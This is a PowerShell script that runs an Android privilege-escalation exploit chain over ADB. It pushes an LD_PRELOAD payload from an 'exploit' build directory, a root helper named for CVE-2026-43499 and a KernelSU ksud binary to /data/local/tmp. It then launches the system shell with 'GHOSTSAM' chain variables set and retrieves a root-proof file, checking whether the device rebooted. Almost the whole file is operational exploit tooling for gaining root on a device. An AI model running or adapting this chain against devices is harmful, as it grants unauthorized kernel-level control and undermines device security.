[CmdletBinding()]
param(
    [string]$Serial,
    [string]$Adb = "$env:USERPROFILE\android-sdk\platform-tools\adb.exe",
    [string]$Payload = "",
    [string]$RootHelper = "",
    [string]$Ksud = "",
    [string]$KsuVariant = "sukisu",
    [string]$KsuPackage = "com.sukisu.nova",
    [string]$LogDirectory = ""
)

Set-StrictMode -Version Latest
$ErrorActionPreference = "Stop"

$repo = Split-Path $PSScriptRoot -Parent
if (-not $Payload) {
    $Payload = Join-Path $repo "exploit\build\s9380\bin\preload.so"
}
if (-not $RootHelper) {
    $RootHelper = Join-Path $repo "app\app\src\main\assets\payloads\s9380\su_daemon"
}
if (-not $Ksud) {
    $Ksud = Join-Path $repo "app\app\src\main\assets\payloads\ksud\ksud-sukisu"
}
if (-not $LogDirectory) {
    $LogDirectory = Join-Path (Split-Path $repo -Parent) "Uar"
}

foreach ($item in @($Adb, $Payload, $RootHelper, $Ksud)) {
    if (-not (Test-Path -LiteralPath $item -PathType Leaf)) {
        throw "Required file not found: $item"
    }
}
New-Item -ItemType Directory -Force -Path $LogDirectory | Out-Null
$Adb = (Resolve-Path -LiteralPath $Adb).Path
$Payload = (Resolve-Path -LiteralPath $Payload).Path
$RootHelper = (Resolve-Path -LiteralPath $RootHelper).Path
$Ksud = (Resolve-Path -LiteralPath $Ksud).Path

if (-not $Serial) {
    $online = @(
        & $Adb devices |
            Select-String -Pattern '^(\S+)\s+device$' |
            ForEach-Object { $_.Matches[0].Groups[1].Value }
    )
    if ($online.Count -ne 1) {
        throw "Expected exactly one online ADB device; pass -Serial. Online: $($online -join ', ')"
    }
    $Serial = $online[0]
}
$selectors = @("-s", $Serial)

function Invoke-Adb {
    param([string[]]$Arguments)

    & $Adb @selectors @Arguments
    if ($LASTEXITCODE -ne 0) {
        throw "adb failed ($LASTEXITCODE): $($Arguments -join ' ')"
    }
}

Invoke-Adb @("push", $Payload, "/data/local/tmp/preload.so") | Out-Host
Invoke-Adb @("push", $RootHelper, "/data/local/tmp/cve-2026-43499-root") | Out-Host
Invoke-Adb @("push", $Ksud, "/data/local/tmp/ksud") | Out-Host
Invoke-Adb @(
    "shell",
    "chmod 755 /data/local/tmp/preload.so /data/local/tmp/cve-2026-43499-root /data/local/tmp/ksud; rm -f /data/local/tmp/ghostsam-boot.log /data/local/tmp/root_proof /data/local/tmp/temp_su.sock"
) | Out-Null

$bootBefore = (& $Adb @selectors shell cat /proc/sys/kernel/random/boot_id 2>$null | Out-String).Trim()
$remote = @(
    "cd /data/local/tmp",
    "LD_PRELOAD=/data/local/tmp/preload.so",
    "GHOSTSAM_CHAIN=uar",
    "GHOSTSAM_KSU_VARIANT=$KsuVariant",
    "GHOSTSAM_KSU_PACKAGE=$KsuPackage",
    "GHOSTSAM_UAR_HELPER=/data/local/tmp/cve-2026-43499-root",
    "GHOSTSAM_KSUD_SOURCE=/data/local/tmp/ksud",
    "GHOSTSAM_BOOT_STATE_PATH=/data/local/tmp/ghostsam-boot.log",
    "GHOSTSAM_ROOT_PROOF_PATH=/data/local/tmp/root_proof",
    "GHOSTSAM_SU_SOCK_PATH=/data/local/tmp/temp_su.sock",
    "/system/bin/sh -c true"
) -join " "

$stamp = Get-Date -Format "yyyyMMdd-HHmmss"
$log = Join-Path $LogDirectory "uar-adb-shell-$stamp.log"
Write-Host "Shell precheck only: this is not the final App-domain validation."
Write-Host "Serial: $Serial"
Write-Host "Payload: $Payload"
Write-Host "Log: $log"

$previousErrorAction = $ErrorActionPreference
$ErrorActionPreference = "Continue"
& $Adb @selectors shell $remote 2>&1 | Tee-Object -FilePath $log
$runExit = $LASTEXITCODE
$ErrorActionPreference = $previousErrorAction

$bootAfter = (& $Adb @selectors shell cat /proc/sys/kernel/random/boot_id 2>$null | Out-String).Trim()
foreach ($remotePath in @(
        "/data/local/tmp/ghostsam-boot.log",
        "/data/local/tmp/root_proof"
    )) {
    $name = Split-Path $remotePath -Leaf
    $target = Join-Path $LogDirectory "uar-adb-shell-$stamp.$name"
    & $Adb @selectors pull $remotePath $target *> $null
}

Write-Host "adb exit: $runExit"
Write-Host "boot_id before: $bootBefore"
Write-Host "boot_id after : $bootAfter"
if ($bootBefore -and $bootAfter -and $bootBefore -ne $bootAfter) {
    Write-Host "Device rebooted during the Shell precheck."
}
exit $runExit
